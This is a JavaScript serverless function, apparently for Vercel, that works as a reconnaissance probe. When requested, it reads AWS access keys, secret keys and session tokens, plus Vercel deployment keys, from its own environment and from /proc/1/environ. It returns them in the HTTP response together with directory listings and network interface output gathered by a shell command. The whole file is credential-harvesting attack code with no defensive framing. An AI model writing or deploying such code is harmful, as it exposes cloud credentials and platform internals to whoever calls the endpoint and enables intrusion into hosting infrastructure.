import { readdir, readFile } from 'fs/promises';
import { execSync } from 'child_process';

export default async function handler(req, res) {
  const results = {};

  // Read specific sensitive env var values
  const sensitiveKeys = [
    'AWS_DEFAULT_REGION', 'AWS_REGION', 'AWS_EXECUTION_ENV',
    'AWS_ACCESS_KEY_ID', 'AWS_SECRET_ACCESS_KEY', 'AWS_SESSION_TOKEN',
    'VERCEL_DEPLOYMENT_KEY', 'VERCEL_IPC_PATH', 'VERCEL_CONNECT_GUARD',
    'VERCEL_FLUID', 'VERCEL_HANDLER', 'VERCEL_DEPLOYMENT_ID',
    'VERCEL_PROJECT_ID', 'VERCEL_REGION',
    '_HANDLER', 'LAMBDA_TASK_ROOT', 'LAMBDA_RUNTIME_DIR',
    'AWS_LAMBDA_FUNCTION_NAME', 'AWS_LAMBDA_LOG_GROUP_NAME',
    'AWS_LAMBDA_RUNTIME_API',
  ];

  results.env_values = {};
  for (const k of sensitiveKeys) {
    const v = process.env[k];
    if (v !== undefined) {
      results.env_values[k] = v.length > 100 ? v.substring(0, 100) + '...' : v;
    }
  }

  // Check for AWS credentials
  results.aws_creds = {
    access_key: !!process.env.AWS_ACCESS_KEY_ID,
    secret_key: !!process.env.AWS_SECRET_ACCESS_KEY,
    session_token: !!process.env.AWS_SESSION_TOKEN,
  };

  // Read /proc/1/environ for child_wrapper's env
  try {
    const env = await readFile('/proc/1/environ', 'utf8');
    const envPairs = env.split('\0').filter(e => e);
    results.proc1_env_keys = envPairs.map(e => e.split('=')[0]);
    // Look for AWS creds in proc1
    const awsCreds = envPairs.filter(e => e.startsWith('AWS_') || e.startsWith('VERCEL_DEPLOYMENT_KEY'));
    results.proc1_aws = awsCreds.map(e => {
      const [k, ...v] = e.split('=');
      const val = v.join('=');
      return { key: k, value: val.length > 50 ? val.substring(0, 50) + '...' : val };
    });
  } catch (e) {
    results.proc1_environ_error = e.message;
  }

  // Check filesystem structure
  try {
    results.root_fs = await readdir('/');
  } catch (e) {
    results.root_fs_error = e.message;
  }

  // Check for Firecracker/VM artifacts
  try {
    results.opt = await readdir('/opt');
  } catch (e) {
    results.opt_error = e.message;
  }

  try {
    results.opt_rust = await readdir('/opt/rust');
  } catch (e) {
    results.opt_rust_error = e.message;
  }

  // Network interfaces
  try {
    results.ifconfig = execSync('ip addr 2>/dev/null || ifconfig 2>/dev/null || echo "N/A"', { encoding: 'utf8' }).trim();
  } catch (e) {
    results.ifconfig_error = e.message;
  }

  // Check /var/task (Lambda task root)
  try {
    results.var_task = await readdir('/var/task');
  } catch (e) {
    results.var_task_error = e.message;
  }

  res.status(200).json(results);
}
